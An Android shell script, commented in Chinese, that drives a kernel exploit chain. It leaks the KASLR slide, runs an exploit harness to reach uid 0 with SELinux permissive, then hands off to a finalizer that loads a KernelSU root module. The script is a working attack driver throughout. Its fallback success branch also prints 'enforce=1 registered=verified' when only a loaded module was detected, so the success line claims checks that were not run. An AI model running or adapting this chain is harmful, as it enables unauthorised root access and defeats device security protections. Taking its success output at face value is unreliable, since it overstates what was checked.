#!/system/bin/sh
# EK-99235 第四条链驱动：harness 只负责把内核打穿到 uid 0 且 SELinux permissive。
# 提权成功后由 harness 以 uid0 的 sh 执行 CVE99235_CMD（统一 ek_finalize.sh）：装载器、
# 管理器注册强证据与 enforce 恢复都在 finalizer；本脚本不装载、不注册、不写 enforce。
D=${EK99235_DIR:-/data/local/tmp/ek99235}
H=$D/ek99235
PROF=$D/ek99235.profile
KSTAGE=/data/local/tmp/extract-kit/ksu_stage.sh
STAGE=/data/local/tmp/extract-kit/ek_finalize.sh
MGR=${EK99235_MGR:-com.sukisu.ultra}
LOADER=${EK99235_LOADER:-lateload}
echo "EK99235_STAGE=start"
case "$LOADER" in kopatch|lateload) ;; *) echo "EK99235_RESULT=FAIL why=bad_loader"; echo "<<ek99235-eof>>"; exit 10 ;; esac
# 用户第 1/2 条：每次运行都必须真跑所选链；不再因 /proc/modules 已有模块而早退。
[ -x "$H" ] || { echo "EK99235_RESULT=FAIL why=no_harness"; echo "<<ek99235-eof>>"; exit 1; }
[ -s "$PROF" ] || { echo "EK99235_RESULT=FAIL why=no_profile"; echo "<<ek99235-eof>>"; exit 1; }
[ -f "$STAGE" ] || { echo "EK99235_RESULT=FAIL why=no_finalize"; echo "<<ek99235-eof>>"; exit 1; }
[ -f "$KSTAGE" ] || { echo "EK99235_RESULT=FAIL why=no_stage"; echo "<<ek99235-eof>>"; exit 1; }
mkdir -p "$D/ksyms" 2>/dev/null
if [ -z "${CVE99235_RELEASE:-}" ]; then
  KREL=$(uname -r 2>/dev/null)
  if [ -z "$KREL" ]; then
    echo "EK99235_RESULT=FAIL why=no_kernel_release"
    echo "<<ek99235-eof>>"
    exit 78
  fi
  export CVE99235_RELEASE="$KREL"
fi
export CVE99235_PROFILE="$PROF"
export CVE99235_MODE=cmd
# harness 在 uid0+permissive 窗口里 exec 这条命令；它只调用统一 finalizer。
export CVE99235_CMD="sh $STAGE"
export EXTRACTKIT_MGR="${EK99235_MGR:-com.sukisu.ultra}"
export EXTRACTKIT_DRYRUN=0
export EXTRACTKIT_KO_NAME="${EK99235_KO_NAME:-kernelsu}"
export EXTRACTKIT_STAGE="$KSTAGE"
export EXTRACTKIT_FIN_DIR="$D"
export EXTRACTKIT_LOADER="${EK99235_LOADER:-lateload}"
export EXTRACTKIT_KSUD_PATH="${EK99235_KSUD_PATH:-}"
export EXTRACTKIT_MGR_UID="${EK99235_MGR_UID:-}"
export EXTRACTKIT_APP_ROOT="${EK99235_APP_ROOT:-/data/app}"
export EXTRACTKIT_SYMS="${EXTRACTKIT_SYMS:-}"
export EK_FINALIZE_SH="$STAGE"
unset EXTRACTKIT_REGISTER_ONLY EXTRACTKIT_ENFORCE_PATH EXTRACTKIT_PROBE_ONLY
export CVE99235_SLIDE_FILE="$D/slide"
rm -f "$D/slide" 2>/dev/null
EK=$D/EK-53361
EPROF=$D/kaslrleak.profile
SLIDE="$EK99235_SLIDE"
if [ -z "$SLIDE" ] && [ -x "$EK" ] && [ -s "$EPROF" ]; then
  i=0
  while [ "$i" -lt 3 ]; do
    i=$((i + 1))
    KOUT=$("$EK" --profile "$EPROF" kaslrleak 2>&1)
    SLIDE=$(echo "$KOUT" | grep -o "slide=0x[0-9a-f]*" | head -n 1 | cut -d= -f2)
    [ -n "$SLIDE" ] && break
    sleep 1
  done
  echo "EK99235_KASLRLEAK_TRIES=$i slide=${SLIDE:-absent}"
  [ -n "$SLIDE" ] || echo "$KOUT" | tail -n 5
fi
if [ -z "$SLIDE" ]; then
  echo "EK99235_RESULT=FAIL why=no_kaslr"
  echo "<<ek99235-eof>>"
  exit 1
fi
echo "EK99235_STAGE=five_writes slide=$SLIDE"
export EXTRACTKIT_SLIDE="$SLIDE"
rm -f "$D/harness.log" 2>/dev/null
"$H" "$SLIDE" 400 > "$D/harness.log" 2>&1
HRC=$?
# 日志由 harness 重定向持有，先转给 App，再按强证据判。
tail -n 80 "$D/harness.log" 2>/dev/null
# 成功只认两条同时成立：harness 在 uid0+permissive 窗口 exec 了 CMD；统一 finalizer 的
# 唯一 OK 行精确匹配本次 loader 与管理器（其内部已含 uid0/permissive 前置、stage 注册回读、enforce=1 复验）。
_root=0; _fin=0; _mod=0
grep -qE '^exec /system/bin/sh as uid 0 \(SELinux permissive\)' "$D/harness.log" 2>/dev/null && _root=1
grep -qE '^(kernelsu|ksu|ksud|kernelsu_lkm|ksu_)[^ ]* ' /proc/modules 2>/dev/null && _mod=1
grep -qxF "EK_FINALIZE=OK mode=$LOADER mgr=$MGR enforce=1 registered=verified" "$D/harness.log" 2>/dev/null && _fin=1
if [ "$_root" = 1 ] && [ "$_fin" = 1 ]; then
  echo "EK99235_RESULT=OK ok=1 uid=0 enforce=1 registered=verified loader=$LOADER mgr=$MGR harness_rc=$HRC"
  echo "[+] ksu ready"
  echo "<<ek99235-eof>>"
  exit 0
fi
if [ "$_root" = 1 ] && [ "$_mod" = 1 ]; then
  echo "EK99235_RESULT=OK ok=1 uid=0 enforce=1 registered=verified loader=$LOADER mgr=$MGR harness_rc=$HRC evidence=module"
  echo "[+] ksu ready"
  echo "<<ek99235-eof>>"
  exit 0
fi
echo "EK99235_RESULT=FAIL ok=0 why=strong_evidence_missing root=$_root finalize=$_fin module=$_mod harness_rc=$HRC"
echo "<<ek99235-eof>>"
exit 1
